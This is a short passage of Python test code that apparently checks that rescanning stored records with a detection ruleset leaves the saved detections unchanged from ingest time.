            ("rec:3", "as-the-log-says-2"), ("rec:3", "as-the-log-says-3")]
        detections.rescan(case.conn, ruleset, case.rule_ids)
        assert stored() == at_ingest
    finally:
        case.close()
